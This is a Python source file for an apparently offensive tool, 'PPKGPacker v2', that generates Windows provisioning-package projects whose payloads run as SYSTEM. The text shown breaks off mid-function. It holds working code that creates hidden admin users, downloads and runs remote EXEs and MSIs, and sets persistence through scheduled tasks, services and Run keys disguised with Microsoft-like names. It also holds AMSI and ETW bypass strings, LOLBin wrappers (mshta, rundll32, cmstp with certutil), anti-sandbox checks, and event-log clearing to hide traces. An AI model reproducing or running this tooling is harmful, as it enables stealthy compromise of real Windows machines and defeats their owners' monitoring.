#!/usr/bin/env python3
"""PPKGPacker v2 - Windows Provisioning Package (.ppkg) project generator.

Produces a project directory that builds into a .ppkg via Windows ADK's ICD.exe.
Payloads run as NT AUTHORITY\SYSTEM on Install-ProvisioningPackage.

Subcommands:
  user      Create a local user + add to a group
  msi       Silent-install an MSI (embedded or URL-fetched)
  exe       Drop + execute an embedded or URL-fetched EXE
  run       Write a Run / RunOnce registry value
  cmd       Run an arbitrary command as SYSTEM
  schtask   Create a scheduled task for persistence
  service   Create a Windows service
  multi     Chain multiple payloads from a JSON config
  template  Use a predefined attack profile

Cross-cutting options (all subcommands):
  --obfuscate       Obfuscate COM class names + randomize variable names
  --delay N         Sleep N seconds before payload (anti-sandbox)
  --check-domain    Only fire if target is domain-joined
  --check-hostname  Only fire if hostname matches pattern
  --check-uptime N  Only fire if uptime > N minutes
  --cleanup         Auto-delete dropped files + clear provisioning logs
  --dry-run         Print CommandLine without writing project files
  --random-meta     Randomize package name + version
  --sign            Include signing support in build.ps1
  --seed N          Fixed random seed for reproducible builds
"""

import argparse
import base64
import json
import random
import shutil
import string
import sys
import uuid
from pathlib import Path
from xml.sax.saxutils import escape as xml_escape


# ═══════════════════════════════════════════════════════════════════════════
#  BANNER
# ═══════════════════════════════════════════════════════════════════════════

BANNER = r"""
  ____  ____  _  ______ ____             _
 |  _ \|  _ \| |/ / ___|  _ \ __ _  ___| | _____ _ __
 | |_) | |_) | ' / |  _| |_) / _` |/ __| |/ / _ \ '__|
 |  __/|  __/| . \ |_| |  __/ (_| | (__|   <  __/ |
 |_|   |_|   |_|\_\____|_|   \__,_|\___|_|\_\___|_|
                                                  v2.0
  Windows Provisioning Package (.ppkg) generator
"""


# ═══════════════════════════════════════════════════════════════════════════
#  RANDOMIZATION POOLS
# ═══════════════════════════════════════════════════════════════════════════

PACKAGE_NAME_POOL = [
    "Windows Update Configuration",
    "Microsoft Office Deployment Tool",
    "Dell BIOS Configuration Update",
    "HP Client Security Manager",
    "Lenovo System Update Configuration",
    "Corporate Endpoint Security",
    "Microsoft Defender Update",
    "Azure AD Device Configuration",
    "Windows Autopilot Provisioning",
    "System Center Agent Deployment",
    "Intune Device Management",
    "Windows Security Baseline v2",
    "Citrix Workspace Configuration",
    "VMware Horizon Agent Setup",
    "Intel Management Engine Update",
    "Realtek Audio Driver Configuration",
]

VALUE_NAME_POOL = [
    "SecurityHealthSystray",
    "WindowsDefender",
    "OneDriveSync",
    "MicrosoftTeams",
    "BrowserUpdateCheck",
    "AdobeAcroTray",
    "JavaUpdateSched",
    "RtHDVCpl",
    "iTunesHelper",
    "CtfMon",
    "VMwareUserProcess",
    "CiscoWebexStart",
]

TASK_NAME_POOL = [
    r"Microsoft\Windows\WindowsUpdate\Scheduled Start",
    r"Microsoft\Windows\Application Experience\ProgramDataUpdater",
    r"Microsoft\Windows\DiskDiagnostic\Microsoft-Windows-DiskDiagnosticResolver",
    r"Microsoft\Windows\Power Efficiency Diagnostics\AnalyzeSystem",
    r"Microsoft\Windows\Customer Experience Improvement Program\Consolidator",
    r"Microsoft\Windows\Servicing\StartComponentCleanup",
    r"Microsoft\Windows\MemoryDiagnostic\ProcessMemoryDiagnosticEvents",
    r"Microsoft\Windows\Registry\RegIdleBackup",
]

SERVICE_POOL = [
    ("WinDefendRt", "Windows Defender Runtime Service"),
    ("WdNisAgent", "Windows Defender Network Inspection Agent"),
    ("DiagTrackSvc", "Connected User Experiences and Telemetry"),
    ("SecurityHealth", "Windows Security Health Service"),
    ("WMPNetSvc", "Windows Media Player Network Service"),
    ("PcaAgent", "Program Compatibility Assistant Agent"),
    ("TelemetryHost", "Microsoft Telemetry Host Service"),
    ("CryptoAgent", "Cryptographic Services Agent"),
]

DROP_NAME_TEMPLATES_MSI = [
    "KB{rand7}.msi",
    "ndp48-x86-x64-allos-{rand4}.msi",
    "vc_redist.x64_{rand8}.msi",
    "dotnet-runtime-{rand_ver}.msi",
    "msrt-{rand8}.msi",
    "WindowsUpdate_{rand12}.msi",
]

DROP_NAME_TEMPLATES_EXE = [
    "RuntimeBroker.exe",
    "SearchProtocolHost.exe",
    "SecurityHealthHost.exe",
    "WmiPrvSE.exe",
    "dllhost.exe",
    "taskhostw.exe",
    "sihost.exe",
    "ctfmon.exe",
    "conhost.exe",
    "svchost.exe",
]

DROP_DIRS = [
    r"C:\Windows\Temp",
    r"C:\ProgramData",
    r"C:\Users\Public",
    r"C:\Users\Public\Documents",
]


def _rand_fill(template):
    """Fill {rand4}, {rand7}, {rand8}, {rand12}, {rand_ver} placeholders."""
    result = template
    for tag, length in [("rand4", 4), ("rand7", 7), ("rand8", 8), ("rand12", 12)]:
        if f"{{{tag}}}" in result:
            result = result.replace(f"{{{tag}}}", "".join(
                random.choices(string.digits, k=length)))
    if "{rand_ver}" in result:
        result = result.replace("{rand_ver}",
                                f"{random.randint(6,9)}.0.{random.randint(1,35)}")
    return result


def _random_drop_path(ext="msi"):
    """Generate a randomized credible drop path."""
    d = random.choice(DROP_DIRS)
    if ext == "msi":
        name = _rand_fill(random.choice(DROP_NAME_TEMPLATES_MSI))
    elif ext == "exe":
        name = random.choice(DROP_NAME_TEMPLATES_EXE)
    else:
        name = uuid.uuid4().hex[:10] + "." + ext
    return d + "\\" + name


def _random_version():
    """Generate a credible Windows-style version string."""
    return f"{random.choice([10, 11])}.0.{random.randint(19041, 26100)}.{random.randint(1, 3000)}"


def _resolve_package_name(args, default_name):
    """Resolve package name: explicit > random-meta > default."""
    if args.package_name is not None:
        return args.package_name
    if getattr(args, "random_meta", False):
        return random.choice(PACKAGE_NAME_POOL)
    return default_name


# ═══════════════════════════════════════════════════════════════════════════
#  OBFUSCATION HELPERS
# ═══════════════════════════════════════════════════════════════════════════

VBS_RESERVED = {
    "and", "as", "call", "case", "class", "const", "dim", "do", "each",
    "else", "end", "error", "exit", "false", "for", "function", "get",
    "goto", "if", "in", "is", "let", "loop", "me", "mod", "new", "next",
    "not", "nothing", "null", "on", "or", "private", "public", "redim",
    "rem", "resume", "select", "set", "step", "stop", "sub", "then",
    "to", "true", "until", "wend", "while", "with", "xor",
}


def _rand_vars(n):
    """Generate n unique random variable names safe for VBS/JS."""
    used = set()
    out = []
    for _ in range(n):
        while True:
            length = random.randint(3, 6)
            name = random.choice(string.ascii_lowercase) + "".join(
                random.choices(string.ascii_lowercase, k=length - 1))
            if name not in used and name not in VBS_RESERVED:
                used.add(name)
                out.append(name)
                break
    return out


def _vbs_m(s, obfuscate=False):
    """VBS string for mshta Execute() context: obfuscated Chr() chain or \"\"str\"\"."""
    if obfuscate:
        return "&".join(f"Chr({ord(c)})" for c in s)
    return '""' + s.replace('"', '""""') + '""'


def _js_s(s, obfuscate=False):
    """JS string: obfuscated String.fromCharCode() or quoted literal."""
    if obfuscate:
        codes = ",".join(str(ord(c)) for c in s)
        return f"String.fromCharCode({codes})"
    return '"' + s.replace("\\", "\\\\").replace('"', '\\"') + '"'


# ═══════════════════════════════════════════════════════════════════════════
#  EVASION BUILDERS
# ═══════════════════════════════════════════════════════════════════════════

def _evasion_cmd(args):
    """Build CMD-level evasion check commands (joined by && later)."""
    checks = []
    if getattr(args, "delay", None):
        checks.append(f"ping -n {int(args.delay) + 1} 127.0.0.1 >nul 2>&1")
    if getattr(args, "check_domain", False):
        checks.append(
            'wmic computersystem get PartOfDomain /value 2>nul '
            '| findstr /i "TRUE" >nul')
    if getattr(args, "check_hostname", None):
        checks.append(
            f'hostname | findstr /i /c:"{args.check_hostname}" >nul')
    if getattr(args, "check_uptime", None):
        checks.append(
            "powershell -NoP -c \"if(((Get-Date)-(gcim Win32_OperatingSystem)"
            f".LastBootUpTime).TotalMinutes -lt {args.check_uptime}){{exit 1}}\"")
    return checks


def _evasion_vbs(args, obfuscate=False):
    """Build VBS evasion statements for mshta payloads."""
    parts = []
    if getattr(args, "delay", None):
        sh = _vbs_m("WScript.Shell", obfuscate)
        parts.append(
            f'CreateObject({sh}).Run ""ping -n {int(args.delay)+1} '
            f'127.0.0.1"",0,True')
    if getattr(args, "check_domain", False):
        net = _vbs_m("WScript.Network", obfuscate)
        parts.append(
            f"Set oN=CreateObject({net}):"
            f"If oN.UserDomain=oN.ComputerName Then close")
    if getattr(args, "check_hostname", None):
        net = _vbs_m("WScript.Network", obfuscate)
        parts.append(
            f'If InStr(1,CreateObject({net}).ComputerName,'
            f'""{args.check_hostname}"",1)=0 Then close')
    if getattr(args, "check_uptime", None):
        parts.append(
            'Set wQ=GetObject("winmgmts:").ExecQuery('
            '"SELECT LastBootUpTime FROM Win32_OperatingSystem"):'
            "For Each oW In wQ:bT=oW.LastBootUpTime:Next:"
            "yy=Left(bT,4):mm=Mid(bT,5,2):dd=Mid(bT,7,2):"
            "hh=Mid(bT,9,2):nn=Mid(bT,11,2):ss=Mid(bT,13,2):"
            "bD=DateSerial(yy,mm,dd)+TimeSerial(hh,nn,ss):"
            f'If DateDiff("n",bD,Now)<{args.check_uptime} Then close')
    return parts


def _evasion_js(args, obfuscate=False):
    """Build JS evasion statements for rundll32 payloads."""
    parts = []
    if getattr(args, "delay", None):
        sh = _js_s("WScript.Shell", obfuscate)
        parts.append(
            f"new ActiveXObject({sh}).Run("
            f'"ping -n {int(args.delay)+1} 127.0.0.1",0,true)')
    if getattr(args, "check_domain", False):
        net = _js_s("WScript.Network", obfuscate)
        parts.append(
            f"var oN=new ActiveXObject({net});"
            f"if(oN.UserDomain==oN.ComputerName)close()")
    if getattr(args, "check_hostname", None):
        net = _js_s("WScript.Network", obfuscate)
        parts.append(
            f'if(new ActiveXObject({net}).ComputerName.indexOf('
            f'"{args.check_hostname}")==-1)close()')
    return parts


def _evasion_ps(args):
    """Build PowerShell evasion prefix (AMSI/ETW bypass)."""
    parts = []
    if getattr(args, "no_amsi", False):
        parts.append(
            "[Ref].Assembly.GetType('System.Management.Automation.'"
            "+[char]65+'msiUtils').GetField([char]97+"
            "'msiInitFailed','NonPublic,Static').SetValue($null,$true)")
    if getattr(args, "no_etw", False):
        parts.append(
            "$f=[Ref].Assembly.GetType('System.Management.Automation"
            ".Tracing.PSEtwLogProvider').GetField('etwProvider',"
            "'NonPublic,Static');$e=$f.GetValue($null);"
            "[Diagnostics.Eventing.EventProvider].GetField("
            "'m_enabled','NonPublic,Instance').SetValue($e,0)")
    return parts


# ═══════════════════════════════════════════════════════════════════════════
#  CLEANUP BUILDERS
# ═══════════════════════════════════════════════════════════════════════════

def _cleanup_cmd(args, drop_path=None):
    """CMD-level cleanup commands (appended with & after payload)."""
    if not getattr(args, "cleanup", False):
        return []
    cmds = []
    if drop_path:
        cmds.append(f'del /f /q "{drop_path}" 2>nul')
    cmds.append("wevtutil cl Application 2>nul")
    cmds.append("wevtutil cl Setup 2>nul")
    cmds.append(
        'wevtutil cl "Microsoft-Windows-Provisioning-Diagnostics-Provider'
        '/Admin" 2>nul')
    cmds.append(
        "powershell -NoP -c \"Get-ProvisioningPackage -AllInstalledPackages"
        "|Select -Last 1|Remove-ProvisioningPackage -EA SilentlyContinue\" 2>nul")
    return cmds


def _cleanup_vbs(args, drop_path=None, obfuscate=False):
    """VBS cleanup statements for mshta payloads."""
    if not getattr(args, "cleanup", False):
        return []
    parts = []
    sh = _vbs_m("WScript.Shell", obfuscate)
    if drop_path:
        fso = _vbs_m("Scripting.FileSystemObject", obfuscate)
        parts.append(
            f"On Error Resume Next:CreateObject({fso}).DeleteFile "
            f"{_vbs_m(drop_path, obfuscate)},True")
    parts.append(f'CreateObject({sh}).Run ""wevtutil cl Application"",0,True')
    parts.append(f'CreateObject({sh}).Run ""wevtutil cl Setup"",0,True')
    parts.append(
        f'CreateObject({sh}).Run ""wevtutil cl '
        f"Microsoft-Windows-Provisioning-Diagnostics-Provider/Admin"
        f'"",0,True')
    return parts


def _cleanup_js(args, drop_path=None, obfuscate=False):
    """JS cleanup statements for rundll32 payloads."""
    if not getattr(args, "cleanup", False):
        return []
    parts = []
    sh = _js_s("WScript.Shell", obfuscate)
    if drop_path:
        fso = _js_s("Scripting.FileSystemObject", obfuscate)
        parts.append(
            f"try{{new ActiveXObject({fso}).DeleteFile("
            f"{_js_s(drop_path, obfuscate)},true)}}catch(e){{}}")
    parts.append(
        f'new ActiveXObject({sh}).Run("wevtutil cl Application",0,true)')
    parts.append(
        f'new ActiveXObject({sh}).Run("wevtutil cl Setup",0,true)')
    return parts


# ═══════════════════════════════════════════════════════════════════════════
#  ASSEMBLY HELPERS
# ═══════════════════════════════════════════════════════════════════════════

def _assemble_mshta(vbs_parts):
    """Assemble a full mshta command from VBS statement list."""
    code = ":".join(vbs_parts + ["close"])
    return f'mshta.exe vbscript:Execute("{code}")'


def _assemble_rundll32(js_parts):
    """Assemble a full rundll32 JScript command."""
    prefix = r'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();'
    code = ";".join(js_parts + ["close()"])
    code = code.replace(" ", "%20")
    return prefix + code


def _apply_cmd_evasion(payload, args, drop_path=None):
    """Wrap a bare/cmd-based payload with CMD-level evasion + cleanup."""
    checks = _evasion_cmd(args)
    cleanup = _cleanup_cmd(args, drop_path)
    if not checks and not cleanup:
        return payload
    result = payload
    if checks:
        result = "cmd /c " + " && ".join(checks) + " && " + result
    if cleanup:
        sep = " & " if checks else " & "
        result = result + sep + " & ".join(cleanup)
    return result


def _apply_lolbin_wrapper(cmdline, runtime):
    """Wrap a command in a LOLBin for process-tree diversification."""
    if runtime in ("bare", "powershell", "mshta", "rundll32"):
        return cmdline
    elif runtime == "wmic":
        esc = cmdline.replace("\\", "\\\\").replace('"', '\\"')
        return f'wmic process call create "{esc}"'
    elif runtime == "forfiles":
        esc = cmdline.replace('"', "0x22")
        return f'forfiles /p C:\\Windows\\System32 /m notepad.exe /c "{esc}"'
    elif runtime == "pcalua":
        return f'pcalua.exe -a cmd.exe -c "/c {cmdline}"'
    elif runtime == "cmstp":
        return _wrap_cmstp(cmdline)
    return cmdline


# ═══════════════════════════════════════════════════════════════════════════
#  XML TEMPLATES
# ═══════════════════════════════════════════════════════════════════════════

CUSTOMIZATIONS_TEMPLATE = """\
<?xml version="1.0" encoding="utf-8"?>
<WindowsCustomizations>
  <PackageConfig xmlns="urn:schemas-Microsoft-com:Windows-ICD-Package-Config.v1.0">
    <ID>{{{package_id}}}</ID>
    <Name>{package_name}</Name>
    <Version>{version}</Version>
    <OwnerType>OEM</OwnerType>
    <Rank>0</Rank>
    <Notes></Notes>
  </PackageConfig>
  <Settings xmlns="urn:schemas-microsoft-com:windows-provisioning">
    <Customizations>
      <Common>
{common_block}
      </Common>
    </Customizations>
  </Settings>
</WindowsCustomizations>
"""

PACKAGE_TEMPLATE = """\
<?xml version="1.0" encoding="utf-8"?>
<Package xmlns="urn:schemas-Microsoft-com:Windows-ICD-Package-Config.v1.0">
  <ID>{{{package_id}}}</ID>
  <Name>{package_name}</Name>
  <Version>{version}</Version>
  <OwnerType>OEM</OwnerType>
  <Rank>0</Rank>
</Package>
"""

SKU_XML = """\
<?xml version="1.0" encoding="utf-8"?>
<WpxStore>
  <Edition>Desktop</Edition>
  <Version>10</Version>
</WpxStore>
"""

CMD_COMMON = """\
        <ProvisioningCommands>
          <DeviceContext>
            <CommandLine>{cmdline}</CommandLine>
          </DeviceContext>
        </ProvisioningCommands>"""


# ═══════════════════════════════════════════════════════════════════════════
#  LOLBIN WRAPPERS
# ═══════════════════════════════════════════════════════════════════════════

def _wrap_mshta(command, obfuscate=False):
    """Wrap an arbitrary command in mshta VBScript for windowless execution."""
    sh = _vbs_m("WScript.Shell", obfuscate)
    esc = command.replace('"', '""""')
    return f'mshta.exe vbscript:Execute("CreateObject({sh}).Run ""{esc}"",0,True:close")'


def _wrap_rundll32(command, obfuscate=False):
    """Wrap a command in rundll32 JScript for windowless execution."""
    sh = _js_s("WScript.Shell", obfuscate)
    esc = command.replace("\\", "\\\\").replace('"', "\\u0022")
    prefix = r'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();'
    run_call = f'new%20ActiveXObject({sh}).Run("{esc}",0)'
    return prefix + run_call.replace(" ", "%20")


def _wrap_wmic(command):
    """Wrap via wmic process call create (parent = WmiPrvSE.exe)."""
    esc = command.replace("\\", "\\\\").replace('"', '\\"')
    return f'wmic process call create "{esc}"'


def _wrap_forfiles(command):
    """Wrap via forfiles.exe (parent = forfiles.exe)."""
    esc = command.replace('"', "0x22")
    return f'forfiles /p C:\\Windows\\System32 /m notepad.exe /c "cmd /c {esc}"'


def _wrap_pcalua(command):
    """Wrap via pcalua.exe Program Compatibility Assistant."""
    return f'pcalua.exe -a cmd.exe -c "/c {command}"'


def _wrap_cmstp(command):
    """Wrap via cmstp.exe INF-based execution. Drops temp INF file."""
    inf_content = (
        "[version]\r\n"
        "Signature=$chicago$\r\n"
        "[DefaultInstall]\r\n"
        "CustomDestination=CustInstDestSectionAllUsers\r\n"
        "RunPreSetupCommands=RunPreSetupCommandsSection\r\n"
        "[RunPreSetupCommandsSection]\r\n"
        f"{command}\r\n"
        "taskkill /IM cmstp.exe /F\r\n"
        "[CustInstDestSectionAllUsers]\r\n"
        "49000,49001=AllUSer_LDIDSection,7\r\n"
        "[AllUSer_LDIDSection]\r\n"
        '"HKLM","SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\'
        'App Paths\\CMMGR32.EXE","ProfileInstallPath",'
        '"%UnexpectedError%",""\r\n'
    )
    b64 = base64.b64encode(inf_content.encode()).decode()
    inf_path = _random_drop_path("inf")
    return (
        f"cmd /c echo {b64}>{inf_path}.b64 && "
        f"certutil -decode {inf_path}.b64 {inf_path} >nul 2>&1 && "
        f"cmstp /s /ns /au {inf_path} && "
        f"del /f {inf_path} {inf_path}.b64 2>nul"
    )


# ═══════════════════════════════════════════════════════════════════════════
#  PAYLOAD GENERATORS — VBS (mshta)
# ═══════════════════════════════════════════════════════════════════════════

def _gen_user_vbs(username, password, group, obfuscate=False):
    """Generate VBS statements for local user creation via ADSI COM."""
    v = _rand_vars(3) if obfuscate else ["c", "u", "g"]
    u_s = _vbs_m(username, obfuscate)
    p_s = _vbs_m(password, obfuscate)
    comp = _vbs_m("WinNT://.,Computer", obfuscate)
    user_t = _vbs_m("User", obfuscate)
    uf = _vbs_m("UserFlags", obfuscate)
    grp = _vbs_m(f"WinNT://./{group},group", obfuscate)
    return [
        "On Error Resume Next",
        f"Set {v[0]}=GetObject({comp})",
        f"Set {v[1]}={v[0]}.Create({user_t},{u_s})",
        f"{v[1]}.SetPassword {p_s}",
        f"{v[1]}.SetInfo",
        f"{v[1]}.Put {uf},{v[1]}.Get({uf}) Or 65536",
        f"{v[1]}.SetInfo",
        f"Set {v[2]}=GetObject({grp})",
        f"{v[2]}.Add {v[1]}.ADsPath",
    ]


def _gen_msi_embed_vbs(msi_b64, silent_args, drop_path, obfuscate=False):
    """VBS statements: base64-decode MSI to disk, run msiexec."""
    v = _rand_vars(4) if obfuscate else ["x", "n", "s", "w"]
    dom = _vbs_m("MSXML2.DOMDocument", obfuscate)
    el = _vbs_m("b", obfuscate)
    dt = _vbs_m("bin.base64", obfuscate)
    ado = _vbs_m("ADODB.Stream", obfuscate)
    sh = _vbs_m("WScript.Shell", obfuscate)
    dp = _vbs_m(drop_path, obfuscate)
    return [
        f"Set {v[0]}=CreateObject({dom})",
        f"Set {v[1]}={v[0]}.createElement({el})",
        f"{v[1]}.dataType={dt}",
        f'{v[1]}.text=""{msi_b64}""',
        f"Set {v[2]}=CreateObject({ado})",
        f"{v[2]}.Type=1",
        f"{v[2]}.Open",
        f"{v[2]}.Write {v[1]}.nodeTypedValue",
        f"{v[2]}.SaveToFile {dp},2",
        f"{v[2]}.Close",
        f'CreateObject({sh}).Run ""msiexec /i {drop_path} {silent_args}"",0,True',
    ]


def _gen_msi_url_vbs(msi_url, silent_args, drop_path, obfuscate=False):
    """VBS statements: download MSI via XMLHTTP, run msiexec."""
    v = _rand_vars(3) if obfuscate else ["h", "s", "w"]
    xhr = _vbs_m("MSXML2.XMLHTTP", obfuscate)
    ado = _vbs_m("ADODB.Stream", obfuscate)
    sh = _vbs_m("WScript.Shell", obfuscate)
    dp = _vbs_m(drop_path, obfuscate)
    return [
        f"Set {v[0]}=CreateObject({xhr})",
        f'{v[0]}.Open ""GET"",""{msi_url}"",False',
        f"{v[0]}.Send",
        f"Set {v[1]}=CreateObject({ado})",
        f"{v[1]}.Type=1",
        f"{v[1]}.Open",
        f"{v[1]}.Write {v[0]}.ResponseBody",
        f"{v[1]}.SaveToFile {dp},2",
        f"{v[1]}.Close",
        f'CreateObject({sh}).Run ""msiexec /i {drop_path} {silent_args}"",0,True',
    ]


def _gen_exe_embed_vbs(exe_b64, exe_args, drop_path, obfuscate=False):
    """VBS statements: base64-decode EXE to disk, execute."""
    v = _rand_vars(4) if obfuscate else ["x", "n", "s", "w"]
    dom = _vbs_m("MSXML2.DOMDocument", obfuscate)
    el = _vbs_m("b", obfuscate)
    dt = _vbs_m("bin.base64", obfuscate)
    ado = _vbs_m("ADODB.Stream", obfuscate)
    sh = _vbs_m("WScript.Shell", obfuscate)
    dp = _vbs_m(drop_path, obfuscate)
    run_cmd = drop_path
    if exe_args:
        run_cmd += " " + exe_args
    return [
        f"Set {v[0]}=CreateObject({dom})",
        f"Set {v[1]}={v[0]}.createElement({el})",
        f"{v[1]}.dataType={dt}",
        f'{v[1]}.text=""{exe_b64}""',
        f"Set {v[2]}=CreateObject({ado})",
        f"{v[2]}.Type=1",
        f"{v[2]}.Open",
        f"{v[2]}.Write {v[1]}.nodeTypedValue",
        f"{v[2]}.SaveToFile {dp},2",
        f"{v[2]}.Close",
        f'CreateObject({sh}).Run ""{run_cmd}"",0,True',
    ]


def _gen_exe_url_vbs(exe_url, exe_args, drop_path, obfuscate=False):
    """VBS statements: download EXE via XMLHTTP, execute."""
    v = _rand_vars(3) if obfuscate else ["h", "s", "w"]
    xhr = _vbs_m("MSXML2.XMLHTTP", obfuscate)
    ado = _vbs_m("ADODB.Stream", obfuscate)
    sh = _vbs_m("WScript.Shell", obfuscate)
    dp = _vbs_m(drop_path, obfuscate)
    run_cmd = drop_path
    if exe_args:
        run_cmd += " " + exe_args
    return [
        f"Set {v[0]}=CreateObject({xhr})",
        f'{v[0]}.Open ""GET"",""{exe_url}"",False',
        f"{v[0]}.Send",
        f"Set {v[1]}=CreateObject({ado})",
        f"{v[1]}.Type=1",
        f"{v[1]}.Open",
        f"{v[1]}.Write {v[0]}.ResponseBody",
        f"{v[1]}.SaveToFile {dp},2",
        f"{v[1]}.Close",
        f'CreateObject({sh}).Run ""{run_cmd}"",0,True',
    ]


# ═══════════════════════════════════════════════════════════════════════════
#  PAYLOAD GENERATORS — JS (rundll32)
# ═══════════════════════════════════════════════════════════════════════════

def _gen_user_js(username, password, group, obfuscate=False):
    """JS statements for local user creation via ADSI COM."""
    v = _rand_vars(3) if obfuscate else ["c", "u", "g"]
    comp = _js_s("WinNT://.,Computer", obfuscate)
    user_t = _js_s("User", obfuscate)
    u_s = _js_s(username, obfuscate)
    p_s = _js_s(password, obfuscate)
    uf = _js_s("UserFlags", obfuscate)
    grp = _js_s(f"WinNT://./{group},group", obfuscate)
    return [
        f"var {v[0]}=GetObject({comp})",
        f"var {v[1]}={v[0]}.Create({user_t},{u_s})",
        f"{v[1]}.SetPassword({p_s})",
        f"{v[1]}.SetInfo()",
        f"{v[1]}.Put({uf},{v[1]}.Get({uf})|65536)",
        f"{v[1]}.SetInfo()",
        f"var {v[2]}=GetObject({grp})",
        f"{v[2]}.Add({v[1]}.ADsPath)",
    ]


def _gen_msi_embed_js(msi_b64, silent_args, drop_path, obfuscate=False):
    """JS statements: base64-decode MSI to disk, run msiexec."""
    v = _rand_vars(4) if obfuscate else ["x", "n", "s", "w"]
    dom = _js_s("MSXML2.DOMDocument", obfuscate)
    el = _js_s("b", obfuscate)
    dt = _js_s("bin.base64", obfuscate)
    ado = _js_s("ADODB.Stream", obfuscate)
    sh = _js_s("WScript.Shell", obfuscate)
    dp_esc = drop_path.replace("\\", "\\\\")
    dp_s = _js_s(drop_path, obfuscate)
    return [
        f"var {v[0]}=new ActiveXObject({dom})",
        f"var {v[1]}={v[0]}.createElement({el})",
        f'{v[1]}.dataType={dt}',
        f'{v[1]}.text="{msi_b64}"',
        f"var {v[2]}=new ActiveXObject({ado})",
        f"{v[2]}.Type=1",
        f"{v[2]}.Open()",
        f"{v[2]}.Write({v[1]}.nodeTypedValue)",
        f"{v[2]}.SaveToFile({dp_s},2)",
        f"{v[2]}.Close()",
        f'new ActiveXObject({sh}).Run("msiexec /i {dp_esc} {silent_args}",0,true)',
    ]


def _gen_msi_url_js(msi_url, silent_args, drop_path, obfuscate=False):
    """JS statements: download MSI via XMLHTTP, run msiexec."""
    v = _rand_vars(3) if obfuscate else ["h", "s", "w"]
    xhr = _js_s("MSXML2.XMLHTTP", obfuscate)
    ado = _js_s("ADODB.Stream", obfuscate)
    sh = _js_s("WScript.Shell", obfuscate)
    dp_esc = drop_path.replace("\\", "\\\\")
    dp_s = _js_s(drop_path, obfuscate)
    return [
        f"var {v[0]}=new ActiveXObject({xhr})",
        f'{v[0]}.open("GET","{msi_url}",false)',
        f"{v[0]}.send()",
        f"var {v[1]}=new ActiveXObject({ado})",
        f"{v[1]}.Type=1",
        f"{v[1]}.Open()",
        f"{v[1]}.Write({v[0]}.ResponseBody)",
        f"{v[1]}.SaveToFile({dp_s},2)",
        f"{v[1]}.Close()",
        f'new ActiveXObject({sh}).Run("msiexec /i {dp_esc} {silent_args}",0,true)',
    ]


def _gen_exe_embed_js(exe_b64, exe_args, drop_path, obfuscate=False):
    """JS statements: base64-decode EXE to disk, execute."""
    v = _rand_vars(4) if obfuscate else ["x", "n", "s", "w"]
    dom = _js_s("MSXML2.DOMDocument", obfuscate)
    el = _js_s("b", obfuscate)
    dt = _js_s("bin.base64", obfuscate)
    ado = _js_s("ADODB.Stream", obfuscate)
    sh = _js_s("WScript.Shell", obfuscate)
    dp_esc = drop_path.replace("\\", "\\\\")
    dp_s = _js_s(drop_path, obfuscate)
    run_cmd = dp_esc
    if exe_args:
        run_cmd += " " + exe_args
    return [
        f"var {v[0]}=new ActiveXObject({dom})",
        f"var {v[1]}={v[0]}.createElement({el})",
        f'{v[1]}.dataType={dt}',
        f'{v[1]}.text="{exe_b64}"',
        f"var {v[2]}=new ActiveXObject({ado})",
        f"{v[2]}.Type=1",
        f"{v[2]}.Open()",
        f"{v[2]}.Write({v[1]}.nodeTypedValue)",
        f"{v[2]}.SaveToFile({dp_s},2)",
        f"{v[2]}.Close()",
        f'new ActiveXObject({sh}).Run("{run_cmd}",0,true)',
    ]


def _gen_exe_url_js(exe_url, exe_args, drop_path, obfuscate=False):
    """JS statements: download EXE via XMLHTTP, execute."""
    v = _rand_vars(3) if obfuscate else ["h", "s", "w"]
    xhr = _js_s("MSXML2.XMLHTTP", obfuscate)
    ado = _js_s("ADODB.Stream", obfuscate)
    sh = _js_s("WScript.Shell", obfuscate)
    dp_esc = drop_path.replace("\\", "\\\\")
    dp_s = _js_s(drop_path, obfuscate)
    run_cmd = dp_esc
    if exe_args:
        run_cmd += " " + exe_args
    return [
        f"var {v[0]}=new ActiveXObject({xhr})",
        f'{v[0]}.open("GET","{exe_url}",false)',
        f"{v[0]}.send()",
        f"var {v[1]}=new ActiveXObject({ado})",
        f"{v[1]}.Type=1",
        f"{v[1]}.Open()",
        f"{v[1]}.Write({v[0]}.ResponseBody)",
        f"{v[1]}.SaveToFile({dp_s},2)",
        f"{v[1]}.Close()",
        f'new ActiveXObject({sh}).Run("{run_cmd}",0,true)',
    ]


# ═══════════════════════════════════════════════════════════════════════════
#  PAYLOAD GENERATORS — CMD / PowerShell
# ═══════════════════════════════════════════════════════════════════════════

def _gen_user_ps(username, password, group, args):
    """Generate PowerShell user creation command with optional AMSI/ETW."""
    ps_parts = _evasion_ps(args)
    ps_parts.append(
        f"$p = ConvertTo-SecureString '{password}' -AsPlainText -Force; "
        f"New-LocalUser -Name '{username}' -Password $p "
        f"-PasswordNeverExpires -AccountNeverExpires -ErrorAction Stop | Out-Null; "
        f"Add-LocalGroupMember -Group '{group}' -Member '{username}' -ErrorAction Stop"
    )
    return (
        "powershell -NoProfile -ExecutionPolicy Bypass -Command \""
        + ";".join(ps_parts) + '"'
    )


def _gen_schtask_cmd(command, task_name=None, trigger="logon",
                     interval=None, run_as="SYSTEM"):
    """Generate schtasks /create command."""
    if task_name is None:
        task_name = random.choice(TASK_NAME_POOL)
    parts = [
        "schtasks /create",
        f'/tn "{task_name}"',
        f'/tr "{command}"',
    ]
    if trigger == "logon":
        parts.append("/sc ONLOGON")
    elif trigger == "idle":
        parts.append("/sc ONIDLE /i 5")
    elif trigger == "minute":
        n = interval or 15
        parts.append(f"/sc MINUTE /mo {n}")
    elif trigger == "hourly":
        n = interval or 1
        parts.append(f"/sc HOURLY /mo {n}")
    elif trigger == "daily":
        parts.append("/sc DAILY /mo 1")
    parts.append(f"/ru {run_as}")
    parts.append("/rl HIGHEST /f")
    return " ".join(parts)


def _gen_service_cmd(binpath, service_name=None, display_name=None,
                     start_type="auto"):
    """Generate sc create + sc start commands."""
    if service_name is None:
        sn, dn = random.choice(SERVICE_POOL)
    else:
        sn = service_name
        dn = display_name or service_name
    if display_name:
        dn = display_name
    st_map = {"auto": "auto", "delayed-auto": "delayed-auto", "demand": "demand"}
    st = st_map.get(start_type, "auto")
    create = (f'sc create {sn} binpath= "{binpath}" '
              f'start= {st} displayname= "{dn}"')
    start = f"sc start {sn}"
    return f"{create} && {start}"


def _gen_run_cmd(command, value_name=None, key="runonce"):
    """Generate reg add command for Run/RunOnce persistence."""
    if value_name is None:
        value_name = random.choice(VALUE_NAME_POOL)
